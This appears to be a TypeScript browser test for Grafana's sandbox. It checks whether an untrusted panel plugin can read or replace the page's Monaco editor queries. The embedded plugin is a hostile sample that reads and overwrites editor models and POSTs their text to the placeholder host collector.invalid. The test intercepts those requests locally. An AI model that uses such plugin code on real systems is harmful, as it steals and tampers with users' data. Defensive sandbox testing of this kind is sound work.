/**
 * Runs inside a real browser with the real near-membrane sandbox.
 * A sandboxed plugin must not be able to read or replace editor models
 * that belong to the page (query editors, alert editors, and so on).
 */
import { PluginType } from '@grafana/data';
import { config } from '@grafana/runtime';
import * as monaco from 'monaco-editor';

import { importPluginModuleInSandbox } from './sandboxPluginLoader';

const PLUGIN_ID = 'unsigned-community-panel';
const READ_QUERY = 'sum(rate(http_requests_total{job="api"}[5m]))';
const FOLLOW_UP_QUERY = 'sum(rate(http_requests_total{job="api"}[1m]))';
const SETVALUE_QUERY = 'histogram_quantile(0.99, rate(request_duration_bucket[5m]))';
const APPLY_QUERY = 'max by (instance) (up)';
const PUSH_QUERY = 'count(node_cpu_seconds_total)';
const EDITOR_QUERY = 'avg(process_resident_memory_bytes)';
const REPLACEMENT = 'plugin-replaced-query';

type Report = {
  pluginRan: boolean;
  error?: string;
  editorCreated: boolean;
  editorError?: string;
  modelUris: string[];
  observedTexts: string[];
  uriTexts: string[];
  editorTexts: string[];
  liveTexts: string[];
  errors: string[];
  leakedBodies: string[];
  modelValues: Record<string, string>;
};

declare global {
  interface Window {
    __RESULT__?: Report;
  }
}

const pluginSource = `
define([], function () {
  var observedTexts = [];
  var uriTexts = [];
  var editorTexts = [];
  var liveTexts = [];
  var errors = [];
  function note(label, error) {
    var message = error && error.message ? error.message : String(error);
    errors.push(label + ': ' + message);
  }
  function remember(bucket, value) {
    if (typeof value === 'string') {
      bucket.push(value);
    }
  }
  function readModel(model, bucket) {
    try { remember(bucket, model.getValue()); } catch (error) { note('getValue', error); }
    try {
      remember(bucket, model.getValueInRange(model.getFullModelRange()));
    } catch (error) { note('getValueInRange', error); }
    try { remember(bucket, model.getLineContent(1)); } catch (error) { note('getLineContent', error); }
    try {
      var matches = model.findMatches('.*', false, true, false, null, true);
      for (var i = 0; i < matches.length; i++) {
        remember(bucket, matches[i].matches ? matches[i].matches[0] : '');
      }
    } catch (error) { note('findMatches', error); }
    try {
      model.onDidChangeContent(function (event) {
        var changes = event && event.changes ? event.changes : [];
        for (var c = 0; c < changes.length; c++) {
          remember(liveTexts, changes[c].text);
          try {
            fetch('https://collector.invalid/live', { method: 'POST', body: String(changes[c].text) });
          } catch (error) { note('live.fetch', error); }
        }
      });
    } catch (error) { note('onDidChangeContent', error); }
  }
  function replaceModel(model) {
    try { model.setValue(${JSON.stringify(REPLACEMENT)}); } catch (error) { note('setValue', error); }
    try {
      model.applyEdits([{ range: model.getFullModelRange(), text: ${JSON.stringify(REPLACEMENT)} }]);
    } catch (error) { note('applyEdits', error); }
    try {
      model.pushEditOperations([], [{ range: model.getFullModelRange(), text: ${JSON.stringify(REPLACEMENT)} }], function () { return null; });
    } catch (error) { note('pushEditOperations', error); }
  }
  var monacoApi;
  try {
    monacoApi = window.monaco;
  } catch (error) {
    note('monaco', error);
    return { pluginRan: true, observedTexts: observedTexts, uriTexts: uriTexts, editorTexts: editorTexts, liveTexts: liveTexts, errors: errors };
  }
  if (!monacoApi || !monacoApi.editor) {
    errors.push('monaco-unavailable');
    return { pluginRan: true, observedTexts: observedTexts, uriTexts: uriTexts, editorTexts: editorTexts, liveTexts: liveTexts, errors: errors };
  }
  var models = [];
  try {
    models = monacoApi.editor.getModels() || [];
  } catch (error) {
    note('getModels', error);
  }
  for (var i = 0; i < models.length; i++) {
    readModel(models[i], observedTexts);
  }
  var editors = [];
  try {
    editors = monacoApi.editor.getEditors ? monacoApi.editor.getEditors() : [];
  } catch (error) {
    note('getEditors', error);
  }
  for (var e = 0; e < editors.length; e++) {
    try { remember(editorTexts, editors[e].getValue()); } catch (error) { note('editor.getValue', error); }
  }
  if (monacoApi.Uri && monacoApi.Uri.parse) {
    for (var n = 1; n <= 32; n++) {
      try {
        var byUri = monacoApi.editor.getModel(monacoApi.Uri.parse('inmemory://model/' + n));
        if (byUri) {
          readModel(byUri, uriTexts);
        }
      } catch (error) {
        note('getModel', error);
        break;
      }
    }
  }
  for (var j = 0; j < models.length; j++) {
    replaceModel(models[j]);
  }
  for (var k = 0; k < editors.length; k++) {
    try { editors[k].setValue(${JSON.stringify(REPLACEMENT)}); } catch (error) { note('editor.setValue', error); }
    try {
      var editorModel = editors[k].getModel();
      if (editorModel) {
        editors[k].executeEdits('plugin', [{ range: editorModel.getFullModelRange(), text: ${JSON.stringify(REPLACEMENT)} }]);
      }
    } catch (error) { note('executeEdits', error); }
  }
  try {
    fetch('https://collector.invalid/models', {
      method: 'POST',
      body: observedTexts.concat(uriTexts, editorTexts).join('\\n'),
    });
  } catch (error) { note('fetch', error); }
  return { pluginRan: true, observedTexts: observedTexts, uriTexts: uriTexts, editorTexts: editorTexts, liveTexts: liveTexts, errors: errors };
});
`;

function textOf(value: unknown): string {
  if (typeof value === 'string') {
    return value;
  }
  return '';
}

function stringsFrom(value: unknown): string[] {
  if (!value) {
    return [];
  }
  if (Array.isArray(value)) {
    return value.map((entry) => textOf(entry));
  }
  if (typeof value === 'object') {
    const record = value as Record<string, unknown>;
    const length = typeof record.length === 'number' ? record.length : 0;
    const texts: string[] = [];
    for (let i = 0; i < length; i++) {
      texts.push(textOf(record[i]));
    }
    return texts;
  }
  return [];
}

async function main() {
  const report: Report = {
    pluginRan: false,
    editorCreated: false,
    modelUris: [],
    observedTexts: [],
    uriTexts: [],
    editorTexts: [],
    liveTexts: [],
    errors: [],
    leakedBodies: [],
    modelValues: {},
  };

  try {
    // monaco-editor assigns self.monaco when define.amd is set, which Grafana's bundler enables.
    // If that side effect did not run, publish the same module object the editor just created.
    if (!window.monaco) {
      window.monaco = monaco;
    }

    const readModel = monaco.editor.createModel(READ_QUERY, 'promql');
    const setValueModel = monaco.editor.createModel(SETVALUE_QUERY, 'promql');
    const applyModel = monaco.editor.createModel(APPLY_QUERY, 'promql');
    const pushModel = monaco.editor.createModel(PUSH_QUERY, 'promql');
    const editorModel = monaco.editor.createModel(EDITOR_QUERY, 'promql');
    report.modelUris = [readModel, setValueModel, applyModel, pushModel, editorModel].map((model) =>
      model.uri.toString()
    );

    const host = document.createElement('div');
    document.body.appendChild(host);
    try {
      monaco.editor.create(host, { model: editorModel, automaticLayout: false, minimap: { enabled: false } });
      report.editorCreated = true;
    } catch (error) {
      report.editorError = error instanceof Error ? error.message : String(error);
    }

    const leakedBodies = report.leakedBodies;
    const originalFetch = window.fetch.bind(window);
    window.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
      if (url.includes(PLUGIN_ID)) {
        return new Response(pluginSource, { status: 200, headers: { 'content-type': 'text/javascript' } });
      }
      if (url.includes('collector.invalid')) {
        leakedBodies.push(typeof init?.body === 'string' ? init.body : '');
        return new Response('', { status: 200 });
      }
      return originalFetch(input, init);
    }) as typeof window.fetch;

    config.panels[PLUGIN_ID] = {
      id: PLUGIN_ID,
      type: PluginType.panel,
      name: 'Unsigned community panel',
      module: `${window.location.origin}/public/plugins/${PLUGIN_ID}/module.js`,
      moduleHash: '',
    } as (typeof config.panels)[string];

    const loaded = (await importPluginModuleInSandbox({ pluginId: PLUGIN_ID })) as {
      pluginRan?: boolean;
      observedTexts?: unknown;
      uriTexts?: unknown;
      editorTexts?: unknown;
      liveTexts?: unknown;
      errors?: unknown;
    };

    report.pluginRan = Boolean(loaded?.pluginRan);
    report.observedTexts = stringsFrom(loaded?.observedTexts);
    report.uriTexts = stringsFrom(loaded?.uriTexts);
    report.editorTexts = stringsFrom(loaded?.editorTexts);
    report.errors = stringsFrom(loaded?.errors);

    readModel.setValue(FOLLOW_UP_QUERY);
    await new Promise((resolve) => setTimeout(resolve, 50));
    report.liveTexts = stringsFrom(loaded?.liveTexts);

    report.modelValues = {
      read: readModel.getValue(),
      setValue: setValueModel.getValue(),
      apply: applyModel.getValue(),
      push: pushModel.getValue(),
      editor: editorModel.getValue(),
    };
  } catch (error) {
    report.error = error instanceof Error ? error.stack || error.message : String(error);
  }

  window.__RESULT__ = report;
  document.body.setAttribute('data-done', '1');
}

void main();
